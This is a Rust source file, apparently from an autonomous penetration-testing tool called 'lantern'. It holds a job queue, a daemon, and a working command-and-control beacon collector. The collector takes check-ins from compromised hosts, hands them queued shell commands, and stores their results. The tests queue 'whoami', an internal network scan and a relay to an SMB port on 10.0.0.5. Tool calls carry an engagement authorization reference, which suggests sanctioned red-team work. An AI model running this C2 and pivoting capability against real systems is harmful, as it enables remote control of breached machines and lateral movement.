

use crate::run::{self, short_flow_id};
use lantern_core::config::Config;
use lantern_core::storage::models::QueueStatus;
use lantern_core::storage::Db;
use lantern_core::timeutil;
use serde::{Deserialize, Serialize};
use std::time::Duration;

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(default)]
pub(crate) struct QueueOptions {
    pub roles: Option<String>,
    pub offensive: bool,
    pub dry_run: bool,
    pub steps: Option<usize>,
    pub interactive: bool,
    pub autonomous: bool,
    pub workers: usize,
    pub rounds: usize,
    pub intent_turns: usize,
    pub noise_ms: u64,
    pub canary: Option<String>,
    pub test_accounts: Vec<String>,
    pub tenants: Vec<String>,
    pub max_requests_per_host: u32,
    pub max_total_requests: u32,
    pub strict_evidence: bool,
    pub verify_findings: bool,
    pub events: bool,
}

impl Default for QueueOptions {
    fn default() -> Self {
        Self {
            roles: None,
            offensive: false,
            dry_run: false,
            steps: None,
            interactive: false,
            autonomous: false,
            workers: 2,
            rounds: 6,
            intent_turns: 8,
            noise_ms: 200,
            canary: None,
            test_accounts: Vec::new(),
            tenants: Vec::new(),
            max_requests_per_host: 0,
            max_total_requests: 0,
            strict_evidence: false,
            verify_findings: false,
            events: false,
        }
    }
}

#[allow(clippy::too_many_arguments)]
pub fn queue_add(
    config: &Config,
    target: String,
    scope: String,
    roles: Option<String>,
    offensive: bool,
    dry_run: bool,
    steps: Option<usize>,
    autonomous: bool,
    workers: usize,
    rounds: usize,
    intent_turns: usize,
    max_requests_per_host: u32,
    max_total_requests: u32,
) -> anyhow::Result<()> {

    run::parse_roles(roles.as_deref())?;
    let db = Db::open(&config.paths.db())?;
    let options = QueueOptions {
        roles: roles.clone(),
        offensive,
        dry_run,
        steps,
        autonomous,
        workers,
        rounds,
        intent_turns,
        max_requests_per_host,
        max_total_requests,
        ..QueueOptions::default()
    };
    let job = db.enqueue(
        &target,
        &scope,
        roles.as_deref(),
        offensive,
        dry_run,
        steps.map(|s| s as i64),
        Some(&serde_json::to_value(&options)?),
    )?;
    println!("queued job #{} - {target} (scope: {scope})", job.id);
    Ok(())
}

pub fn queue_list(config: &Config, status: Option<String>) -> anyhow::Result<()> {
    let db = Db::open(&config.paths.db())?;
    let filter = status.as_deref().and_then(QueueStatus::parse);
    let jobs = if status.is_some() && filter.is_none() {
        Vec::new()
    } else {
        db.list_queue(filter)?
    };
    if jobs.is_empty() {
        println!(
            "queue is empty{}",
            status.map(|s| format!(" (status={s})")).unwrap_or_default()
        );
        return Ok(());
    }
    println!(
        "{:<6} {:<9} {:<28} {:<21} {:<46} ERROR",
        "ID", "STATUS", "TARGET", "CREATED", "FLOW"
    );
    for j in jobs {
        println!(
            "{:<6} {:<9} {:<28} {:<21} {:<46} {}",
            j.id,
            j.status,
            clip(&j.target, 28),
            timeutil::rfc3339(j.created_at),
            j.flow_id.as_deref().unwrap_or("-"),
            j.error.as_deref().unwrap_or("")
        );
    }
    Ok(())
}

pub fn queue_remove(config: &Config, id: i64) -> anyhow::Result<()> {
    let db = Db::open(&config.paths.db())?;
    if db.remove_queue_job(id)? {
        println!("removed job #{id}");
        Ok(())
    } else {
        anyhow::bail!("no such pending/finished job: #{id}");
    }
}

pub async fn run_daemon(config: Config, poll_interval_secs: u64) -> anyhow::Result<()> {
    println!(
        "lantern daemon: polling {} every {poll_interval_secs}s (Ctrl-C to stop after the \
         current job finishes)",
        config.paths.db().display()
    );

    let c2 = beacon_collector(&config).await;
    if let Some((addr, port)) = &c2 {
        println!("lantern collector: beacon endpoint on http://{addr}:{port}/ingest");
    }

    let mut sigterm = tokio::signal::unix::signal(tokio::signal::unix::SignalKind::terminate())?;
    loop {
        tokio::select! {
            _ = tokio::signal::ctrl_c() => {
                println!("lantern daemon: stopping (SIGINT)");
                return Ok(());
            }
            _ = sigterm.recv() => {
                println!("lantern daemon: stopping (SIGTERM)");
                return Ok(());
            }
            job = claim_one(&config) => {
                match job? {
                    Some(()) => continue,
                    None => tokio::time::sleep(Duration::from_secs(poll_interval_secs)).await,
                }
            }
        }
    }
}

async fn beacon_collector(config: &Config) -> Option<(String, u16)> {
    let port: u16 = std::env::var("LANTERN_C2_PORT")
        .ok()
        .and_then(|p| p.parse().ok())
        .unwrap_or(0);
    let expected_token = std::env::var("LANTERN_C2_TOKEN")
        .ok()
        .filter(|t| !t.trim().is_empty())
        .map(|t| t.trim().to_string());
    let Ok(listener) = tokio::net::TcpListener::bind(("0.0.0.0", port)).await else {
        eprintln!(
            "lantern collector: port {port} unavailable, beacon ingest DISABLED — beacons will check in and fail silently"
        );
        return None;
    };
    let addr = listener
        .local_addr()
        .map(|a| a.to_string())
        .unwrap_or_default();
    let (host, port_str) = addr.split_once(':')?;
    let port_num: u16 = port_str.parse().ok()?;
    let data_root = config.paths.root.clone();
    let expected = std::sync::Arc::new(expected_token);
    tokio::spawn(async move {
        loop {
            let Ok((mut sock, _)) = listener.accept().await else {
                break;
            };
            let root = data_root.clone();
            let expected = expected.clone();
            tokio::spawn(async move {
                use tokio::io::{AsyncReadExt, AsyncWriteExt};
                let mut buf = vec![0u8; 65_536];
                let mut total = 0usize;
                loop {
                    match tokio::time::timeout(
                        Duration::from_secs(15),
                        sock.read(&mut buf[total..]),
                    )
                    .await
                    {
                        Ok(Ok(0)) | Err(_) => break,
                        Ok(Ok(n)) => {
                            total += n;
                            if total >= buf.len() || buf[total - 1..total] == *b"\n" {
                                break;
                            }
                        }
                        Ok(Err(_)) => break,
                    }
                }
                let req = String::from_utf8_lossy(&buf[..total]);
                let mut auth = String::new();
                let mut host_id = String::new();
                let mut body = String::new();
                if let Some(idx) = req.find("\r\n\r\n") {
                    for line in req[..idx].lines() {
                        let lower = line.to_lowercase();
                        if lower.starts_with("x-lntn-auth:") {
                            auth = line[12..].trim().to_string();
                        }
                        if lower.starts_with("x-lntn-host:") {
                            host_id = line[12..].trim().to_string();
                        }
                    }
                    body = req[idx + 4..].to_string();
                }
                let ok = valid_host_id(&host_id)
                    && valid_auth(&auth, expected.as_deref())
                    && req.starts_with("POST /ingest");
                if ok {
                    let dir = root.join("beacons");
                    let _ = std::fs::create_dir_all(&dir);
                    let count = std::fs::read_dir(&dir)
                        .map(|rd| rd.count())
                        .unwrap_or(0);
                    if count > 20_000 {
                        let _ = sock
                            .write_all(b"HTTP/1.1 503 Service Unavailable\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
                            .await;
                        let _ = sock.shutdown().await;
                        return;
                    }
                    let stamp = std::time::SystemTime::now()
                        .duration_since(std::time::UNIX_EPOCH)
                        .unwrap_or_default()
                        .as_secs();
                    let _ = std::fs::write(
                        dir.join(format!("{host_id}_{stamp}.txt")),
                        format!("auth={auth}\nhost={host_id}\n\n{body}"),
                    );
                    for line in body.lines() {
                        let line = line.trim();
                        let Some(rest) = line.strip_prefix("result:") else {
                            continue;
                        };
                        let Some((result_id, output)) = rest.split_once(':') else {
                            continue;
                        };
                        if !valid_job_id(result_id) {
                            continue;
                        }
                        let results_dir = root
                            .join("beacon_jobs")
                            .join(&host_id)
                            .join("results");
                        let _ = std::fs::create_dir_all(&results_dir);
                        let _ = std::fs::write(
                            results_dir.join(format!("{result_id}.txt")),
                            output,
                        );
                    }
                    let jobs_root = root.join("beacon_jobs").join(&host_id);
                    let pending_dir = jobs_root.join("pending");
                    let sent_dir = jobs_root.join("sent");
                    let _ = std::fs::create_dir_all(&pending_dir);
                    let _ = std::fs::create_dir_all(&sent_dir);
                    let mut entries: Vec<std::fs::DirEntry> = std::fs::read_dir(&pending_dir)
                        .map(|rd| rd.filter_map(|e| e.ok()).collect())
                        .unwrap_or_default();
                    entries.sort_by_key(|e| e.file_name());
                    let mut job_lines = Vec::new();
                    let mut served = Vec::new();
                    for entry in entries.into_iter().take(MAX_JOBS_PER_POLL) {
                        let path = entry.path();
                        let stem = path.file_stem().and_then(|s| s.to_str());
                        let Some(stem) = stem else {
                            continue;
                        };
                        let Some((job_id, _)) = stem.split_once('_') else {
                            continue;
                        };
                        let Ok(command) = std::fs::read_to_string(&path) else {
                            continue;
                        };
                        let command = command.trim();
                        if command.is_empty() || !valid_job_id(job_id) {
                            continue;
                        }
                        job_lines.push(format!("job:{job_id}:{command}"));
                        served.push(entry.path());
                    }
                    for path in served {
                        if let Some(name) = path.file_name() {
                            let _ = std::fs::rename(&path, sent_dir.join(name));
                        }
                    }
                    let mut resp_body = String::from("ok");
                    for line in job_lines {
                        resp_body.push('\n');
                        resp_body.push_str(&line);
                    }
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{resp_body}",
                        resp_body.len()
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                } else {
                    let status = if valid_host_id(&host_id) && !auth.is_empty() {
                        "HTTP/1.1 401 Unauthorized\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                    } else {
                        "HTTP/1.1 400 Bad Request\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                    };
                    let _ = sock.write_all(status.as_bytes()).await;
                }
                let _ = sock.shutdown().await;
            });
        }
    });
    Some((host.to_string(), port_num))
}

fn valid_host_id(host_id: &str) -> bool {
    !host_id.is_empty()
        && host_id.len() <= 64
        && !host_id.starts_with('.')
        && !host_id.contains("..")
        && host_id
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
}

const MAX_JOBS_PER_POLL: usize = 10;

fn valid_job_id(job_id: &str) -> bool {
    !job_id.is_empty()
        && job_id.len() <= 64
        && job_id
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_'))
}

fn valid_auth(auth: &str, expected: Option<&str>) -> bool {
    if let Some(expected) = expected {
        return auth == expected;
    }
    auth.starts_with("lntn-") && auth.len() >= 8
}

async fn claim_one(config: &Config) -> anyhow::Result<Option<()>> {
    let db = Db::open(&config.paths.db())?;
    let Some(job) = db.claim_next_queued()? else {
        return Ok(None);
    };
    println!("lantern daemon: running job #{} - {}", job.id, job.target);

    let options: QueueOptions = match &job.options {
        Some(opts) => serde_json::from_value(opts.clone())?,
        None => QueueOptions {
            roles: job.roles.clone(),
            offensive: job.offensive,
            dry_run: job.dry_run,
            steps: job.steps.map(|s| s as usize),
            ..QueueOptions::default()
        },
    };

    let args = run::Args {
        target: job.target.clone(),
        scope: job.scope.clone(),
        resume_of: None,
        roles: options.roles,
        offensive: options.offensive,
        dry_run: options.dry_run,
        steps: options.steps,
        interactive: false,
        autonomous: options.autonomous,
        workers: options.workers,
        rounds: options.rounds,
        intent_turns: options.intent_turns,
        noise_ms: options.noise_ms,
        canary: options.canary,
        test_accounts: options.test_accounts,
        tenants: options.tenants,
        max_requests_per_host: options.max_requests_per_host,
        max_total_requests: options.max_total_requests,
        strict_evidence: options.strict_evidence,
        verify_findings: options.verify_findings,
        events: false,
    };

    match run::run(config.clone(), args).await {
        Ok(outcome) => {
            db.finish_queue_job(job.id, Some(&outcome.flow_id), None)?;
            println!(
                "lantern daemon: job #{} finished as {}",
                job.id,
                short_flow_id(&outcome.flow_id)
            );
        }
        Err(e) => {
            db.finish_queue_job(job.id, None, Some(&e.to_string()))?;
            println!("lantern daemon: job #{} failed: {e:#}", job.id);
        }
    }
    Ok(Some(()))
}

fn clip(s: &str, max: usize) -> String {
    if s.chars().count() <= max {
        s.to_string()
    } else {
        format!(
            "{}…",
            s.chars().take(max.saturating_sub(1)).collect::<String>()
        )
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    static C2_TOKEN_ENV: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

    async fn post(port: u16, auth: &str, host: &str, body: &str) -> (u16, String) {
        let req = format!(
            "POST /ingest HTTP/1.1\r\nX-LNTN-Auth: {auth}\r\nX-LNTN-Host: {host}\r\nContent-Length: {}\r\n\r\n{body}\n",
            body.len()
        );
        let mut sock = tokio::net::TcpStream::connect(("127.0.0.1", port))
            .await
            .unwrap();
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        sock.write_all(req.as_bytes()).await.unwrap();
        let mut buf = vec![0u8; 4096];
        let n = tokio::time::timeout(Duration::from_secs(5), sock.read(&mut buf))
            .await
            .unwrap()
            .unwrap_or(0);
        let resp = String::from_utf8_lossy(&buf[..n]).to_string();
        let status: u16 = resp
            .lines()
            .next()
            .and_then(|l| l.split_whitespace().nth(1))
            .and_then(|s| s.parse().ok())
            .unwrap_or(0);
        (status, resp)
    }

    fn collector_config(name: &str) -> (Config, std::path::PathBuf) {
        let root =
            std::env::temp_dir().join(format!("lantern-c2-{}-{name}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let mut config = Config::load().unwrap();
        config.paths = lantern_core::config::Paths::new(root.clone());
        config.paths.ensure().unwrap();
        (config, root)
    }

    #[tokio::test]
    async fn the_collector_validates_host_and_auth_at_the_boundary() {
        let _env = C2_TOKEN_ENV.lock().await;
        std::env::remove_var("LANTERN_C2_TOKEN");
        let (config, root) = collector_config("boundary");
        let (host, port) = beacon_collector(&config).await.unwrap();
        assert!(!host.is_empty());

        let (status, _) = post(port, "lntn-abcdef1234567890", "../evil", "v hostname=x").await;
        assert_eq!(status, 400, "traversal host_id must be rejected");

        let (status, _) = post(port, "../evil", "ok-host", "v hostname=x").await;
        assert_eq!(status, 401, "traversal auth must be rejected as unauthorized");

        let (status, _) = post(port, "not-a-lntn-token", "ok-host", "v hostname=x").await;
        assert_eq!(status, 401, "auth without the lntn- prefix must be rejected");

        let (status, _) = post(
            port,
            "lntn-abcdef1234567890",
            "prod-web-01",
            "v hostname=prod-web-01",
        )
        .await;
        assert_eq!(status, 200);
        let dir = root.join("beacons");
        let files: Vec<_> = std::fs::read_dir(&dir)
            .unwrap()
            .filter_map(|e| e.ok())
            .collect();
        assert_eq!(files.len(), 1, "exactly one check-in filed");
        assert!(
            files[0]
                .file_name()
                .to_string_lossy()
                .starts_with("prod-web-01_"),
            "{:?}",
            files[0].file_name()
        );

        std::env::set_var("LANTERN_C2_TOKEN", "lntn-shared-secret-01");
        let (config2, root2) = collector_config("strict");
        let (_, port2) = beacon_collector(&config2).await.unwrap();
        let (status, _) = post(port2, "lntn-abcdef1234567890", "prod-web-01", "v hostname=x").await;
        assert_eq!(status, 401, "a well-formed but wrong token must be rejected");
        let (status, _) = post(port2, "lntn-shared-secret-01", "prod-web-01", "v hostname=x").await;
        assert_eq!(status, 200);
        assert_eq!(
            std::fs::read_dir(root2.join("beacons")).unwrap().count(),
            1,
            "the valid check-in is filed"
        );
        std::env::remove_var("LANTERN_C2_TOKEN");
    }

    #[test]
    fn host_ids_are_validated_at_the_boundary() {
        assert!(valid_host_id("prod-web-01"));
        assert!(valid_host_id("host.example.com"));
        assert!(valid_host_id("a_1"));
        assert!(!valid_host_id("../evil"));
        assert!(!valid_host_id("a/b"));
        assert!(!valid_host_id(".hidden"));
        assert!(!valid_host_id("a..b"));
        assert!(!valid_host_id(""));
        assert!(!valid_host_id(&"x".repeat(65)));
    }

    fn test_config(name: &str) -> Config {
        let root =
            std::env::temp_dir().join(format!("lantern-daemon-{}-{name}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let mut config = Config::load().unwrap();
        config.paths = lantern_core::config::Paths::new(root);
        config.paths.ensure().unwrap();
        config
    }

    #[test]
    fn queue_add_rejects_an_unknown_role_before_touching_the_database() {
        let config = test_config("bad-role");
        let err = queue_add(
            &config,
            "example.com".into(),
            "example.com".into(),
            Some("not-a-role".into()),
            false,
            true,
            None,
            false,
            2,
            6,
            8,
            0,
            0,
        )
        .unwrap_err();
        assert!(err.to_string().contains("unknown role"), "{err}");
        let db = Db::open(&config.paths.db()).unwrap();
        assert!(
            db.list_queue(None).unwrap().is_empty(),
            "nothing queued on a rejected add"
        );
    }

    #[test]
    fn queue_add_list_remove_round_trip() {
        let config = test_config("roundtrip");
        queue_add(
            &config,
            "a.example.com".into(),
            "a.example.com".into(),
            None,
            false,
            true,
            None,
            false,
            2,
            6,
            8,
            0,
            0,
        )
        .unwrap();
        let db = Db::open(&config.paths.db()).unwrap();
        let jobs = db.list_queue(None).unwrap();
        assert_eq!(jobs.len(), 1);
        assert_eq!(jobs[0].target, "a.example.com");

        queue_remove(&config, jobs[0].id).unwrap();
        assert!(db.list_queue(None).unwrap().is_empty());

        let err = queue_remove(&config, 999_999).unwrap_err();
        assert!(err.to_string().contains("no such"), "{err}");
    }

    #[tokio::test]
    async fn a_claimed_job_is_attached_to_the_flow_its_run_created() {
        let config = test_config("claim-flow");
        queue_add(
            &config,
            "example.com".into(),
            "example.com".into(),
            None,
            false,
            true,
            Some(1),
            false,
            2,
            6,
            8,
            0,
            0,
        )
        .unwrap();
        let db = Db::open(&config.paths.db()).unwrap();
        let before = db.list_flows(50).unwrap().len();

        claim_one(&config).await.unwrap().unwrap();

        let flows = db.list_flows(50).unwrap();
        assert_eq!(flows.len(), before + 1, "the run created exactly one flow");
        let jobs = db.list_queue(None).unwrap();
        assert_eq!(jobs.len(), 1);
        assert_eq!(
            jobs[0].flow_id.as_deref(),
            Some(flows[0].id.as_str()),
            "the job is attached to the flow its own run produced"
        );
    }

    #[tokio::test]
    async fn claim_one_runs_a_dry_run_job_to_completion() {
        let config = test_config("claim-dry-run");
        queue_add(
            &config,
            "example.com".into(),
            "example.com".into(),
            None,
            false,
            true, 
            Some(1),
            false,
            2,
            6,
            8,
            0,
            0,
        )
        .unwrap();

        let ran = claim_one(&config).await.unwrap();
        assert!(ran.is_some(), "a pending job was claimed and run");

        let db = Db::open(&config.paths.db()).unwrap();
        let jobs = db.list_queue(None).unwrap();
        assert_eq!(jobs.len(), 1);
        assert_eq!(jobs[0].status, QueueStatus::Done, "{:?}", jobs[0].error);

        assert!(
            claim_one(&config).await.unwrap().is_none(),
            "nothing left to claim"
        );
    }

    #[test]
    fn queue_options_round_trip_through_the_store() {
        let config = test_config("queue-options");
        queue_add(
            &config,
            "b.example.com".into(),
            "b.example.com".into(),
            Some("researcher".into()),
            true,
            true,
            Some(3),
            true,
            4,
            9,
            12,
            33,
            44,
        )
        .unwrap();

        let db = Db::open(&config.paths.db()).unwrap();
        let jobs = db.list_queue(None).unwrap();
        assert_eq!(jobs.len(), 1);
        let stored = jobs[0].options.as_ref().expect("options were stored");
        let o: QueueOptions = serde_json::from_value(stored.clone()).unwrap();
        assert!(o.autonomous);
        assert_eq!(o.workers, 4);
        assert_eq!(o.rounds, 9);
        assert_eq!(o.intent_turns, 12);
        assert_eq!(o.max_requests_per_host, 33);
        assert_eq!(o.max_total_requests, 44);
        assert_eq!(o.steps, Some(3));
        assert!(o.offensive);
        assert!(o.dry_run);
        assert_eq!(o.roles.as_deref(), Some("researcher"));
    }

    #[tokio::test]
    async fn claim_one_runs_a_queued_autonomous_job_with_its_stored_options() {
        let config = test_config("claim-autonomous");
        queue_add(
            &config,
            "example.com".into(),
            "example.com".into(),
            None,
            false,
            true,
            None,
            true,
            2,
            1,
            1,
            0,
            0,
        )
        .unwrap();

        claim_one(&config).await.unwrap().unwrap();

        let db = Db::open(&config.paths.db()).unwrap();
        let jobs = db.list_queue(None).unwrap();
        assert_eq!(jobs.len(), 1);
        assert_eq!(jobs[0].status, QueueStatus::Done, "{:?}", jobs[0].error);
        let flow_id = jobs[0].flow_id.as_deref().expect("the job ran a flow");
        let flow = db.get_flow(flow_id).unwrap().expect("the flow exists");
        assert_eq!(
            flow.options["autonomous"],
            true,
            "the queued job ran in autonomous mode"
        );
    }

    #[tokio::test]
    async fn a_legacy_job_without_stored_options_still_runs_with_the_old_defaults() {
        let config = test_config("claim-legacy");
        let db = Db::open(&config.paths.db()).unwrap();
        let job = db
            .enqueue(
                "example.com",
                "example.com",
                None,
                false,
                true,
                Some(1),
                None,
            )
            .unwrap();
        drop(db);

        claim_one(&config).await.unwrap().unwrap();

        let db = Db::open(&config.paths.db()).unwrap();
        let jobs = db.list_queue(None).unwrap();
        assert_eq!(jobs.len(), 1);
        assert_eq!(jobs[0].id, job.id);
        assert!(jobs[0].options.is_none(), "the legacy row keeps null options");
        assert_eq!(jobs[0].status, QueueStatus::Done, "{:?}", jobs[0].error);
    }

    #[tokio::test]
    async fn the_collector_serves_queued_jobs_and_files_their_results() {
        let _env = C2_TOKEN_ENV.lock().await;
        std::env::remove_var("LANTERN_C2_TOKEN");
        let (config, root) = collector_config("jobs");
        let (_, port) = beacon_collector(&config).await.unwrap();

        let db = std::sync::Arc::new(Db::open(&config.paths.db()).unwrap());
        let budget = std::sync::Arc::new(lantern_core::budget::Budget::new(
            config.data_cap_bytes,
            0,
        ));
        let scope = std::sync::Arc::new(
            lantern_core::scope::Scope::parse("127.0.0.1, localhost").unwrap(),
        );
        let ctx = lantern_tools::ctx::ToolCtx::new(
            std::sync::Arc::new(config.clone()),
            db,
            budget,
            scope,
            Some("beacon-jobs".into()),
            false,
        )
        .unwrap();
        let jobs = lantern_tools::tools::beacon::BeaconJobs;
        use lantern_tools::Tool;
        let out = jobs
            .execute(
                json!({
                    "action": "queue",
                    "host": "prod-web-01",
                    "command": "whoami",
                    "authorization": "ERO-2026-114"
                }),
                &ctx,
            )
            .await
            .unwrap();
        let job_id = out
            .data
            .get("job_id")
            .and_then(|v| v.as_str())
            .unwrap()
            .to_string();

        let (status, resp) = post(
            port,
            "lntn-abcdef1234567890",
            "prod-web-01",
            "v hostname=prod-web-01",
        )
        .await;
        assert_eq!(status, 200);
        assert!(
            resp.contains(&format!("job:{job_id}:whoami")),
            "the check-in response carries the queued job: {resp}"
        );
        let jobs_root = root.join("beacon_jobs").join("prod-web-01");
        assert_eq!(
            std::fs::read_dir(jobs_root.join("pending")).unwrap().count(),
            0,
            "served jobs leave the pending dir"
        );
        assert_eq!(std::fs::read_dir(jobs_root.join("sent")).unwrap().count(), 1);

        let (status, _) = post(
            port,
            "lntn-abcdef1234567890",
            "prod-web-01",
            &format!("v hostname=prod-web-01\nresult:{job_id}:root"),
        )
        .await;
        assert_eq!(status, 200);
        let result_path = jobs_root.join("results").join(format!("{job_id}.txt"));
        assert_eq!(
            std::fs::read_to_string(&result_path).unwrap(),
            "root",
            "the reported result is filed under the job id"
        );

        let out = jobs
            .execute(json!({"action": "list", "host": "prod-web-01"}), &ctx)
            .await
            .unwrap();
        let results = out
            .data
            .get("results")
            .and_then(|v| v.as_array())
            .unwrap();
        assert_eq!(results.len(), 1);
        assert_eq!(
            results[0].get("job_id").and_then(|v| v.as_str()),
            Some(job_id.as_str())
        );
        assert_eq!(results[0].get("output").and_then(|v| v.as_str()), Some("root"));
        let sent = out.data.get("sent").and_then(|v| v.as_array()).unwrap();
        assert_eq!(sent.len(), 1);
        assert_eq!(
            sent[0].get("job_id").and_then(|v| v.as_str()),
            Some(job_id.as_str())
        );
    }

    #[tokio::test]
    async fn the_collector_serves_pivot_jobs_and_files_their_results() {
        let _env = C2_TOKEN_ENV.lock().await;
        std::env::remove_var("LANTERN_C2_TOKEN");
        let (config, root) = collector_config("pivot");
        let (_, port) = beacon_collector(&config).await.unwrap();

        let db = std::sync::Arc::new(Db::open(&config.paths.db()).unwrap());
        let budget = std::sync::Arc::new(lantern_core::budget::Budget::new(
            config.data_cap_bytes,
            0,
        ));
        let scope = std::sync::Arc::new(
            lantern_core::scope::Scope::parse("127.0.0.1, localhost").unwrap(),
        );
        let ctx = lantern_tools::ctx::ToolCtx::new(
            std::sync::Arc::new(config.clone()),
            db,
            budget,
            scope,
            Some("beacon-pivot".into()),
            false,
        )
        .unwrap();
        let pivot = lantern_tools::tools::beacon::BeaconPivot;
        use lantern_tools::Tool;

        let scan = pivot
            .execute(
                json!({
                    "action": "internal-scan",
                    "host": "prod-web-01",
                    "authorization": "ERO-2026-114"
                }),
                &ctx,
            )
            .await
            .unwrap();
        let scan_id = scan
            .data
            .get("job_id")
            .and_then(|v| v.as_str())
            .unwrap()
            .to_string();
        let relay = pivot
            .execute(
                json!({
                    "action": "relay",
                    "host": "prod-web-01",
                    "listen_port": 8443,
                    "target_host": "10.0.0.5",
                    "target_port": 445,
                    "authorization": "ERO-2026-114"
                }),
                &ctx,
            )
            .await
            .unwrap();
        let relay_id = relay
            .data
            .get("job_id")
            .and_then(|v| v.as_str())
            .unwrap()
            .to_string();

        let (status, resp) = post(
            port,
            "lntn-abcdef1234567890",
            "prod-web-01",
            "v hostname=prod-web-01",
        )
        .await;
        assert_eq!(status, 200);
        assert!(
            resp.contains(&format!("job:{scan_id}:lantern-internal-scan")),
            "the check-in response serves the named internal-scan job: {resp}"
        );
        assert!(
            resp.contains(&format!("job:{relay_id}:relay 8443 10.0.0.5:445")),
            "the check-in response serves the relay job: {resp}"
        );

        let (status, _) = post(
            port,
            "lntn-abcdef1234567890",
            "prod-web-01",
            &format!(
                "v hostname=prod-web-01\nresult:{scan_id}:interface=10.0.0.100 open 10.0.0.5:445\nresult:{relay_id}:relay 127.0.0.1:8443 -> 10.0.0.5:445 started"
            ),
        )
        .await;
        assert_eq!(status, 200);

        let jobs_root = root.join("beacon_jobs").join("prod-web-01");
        assert_eq!(
            std::fs::read_to_string(jobs_root.join("results").join(format!("{scan_id}.txt")))
                .unwrap(),
            "interface=10.0.0.100 open 10.0.0.5:445",
            "the internal-scan result is filed under the job id"
        );
        assert_eq!(
            std::fs::read_to_string(jobs_root.join("results").join(format!("{relay_id}.txt")))
                .unwrap(),
            "relay 127.0.0.1:8443 -> 10.0.0.5:445 started",
            "the relay confirmation is filed under the job id"
        );

        let out = pivot
            .execute(json!({"action": "list", "host": "prod-web-01"}), &ctx)
            .await
            .unwrap();
        let results = out
            .data
            .get("results")
            .and_then(|v| v.as_array())
            .unwrap();
        assert_eq!(results.len(), 2);
        let ids: Vec<&str> = results
            .iter()
            .filter_map(|r| r.get("job_id").and_then(|v| v.as_str()))
            .collect();
        assert!(ids.contains(&scan_id.as_str()));
        assert!(ids.contains(&relay_id.as_str()));
    }
}
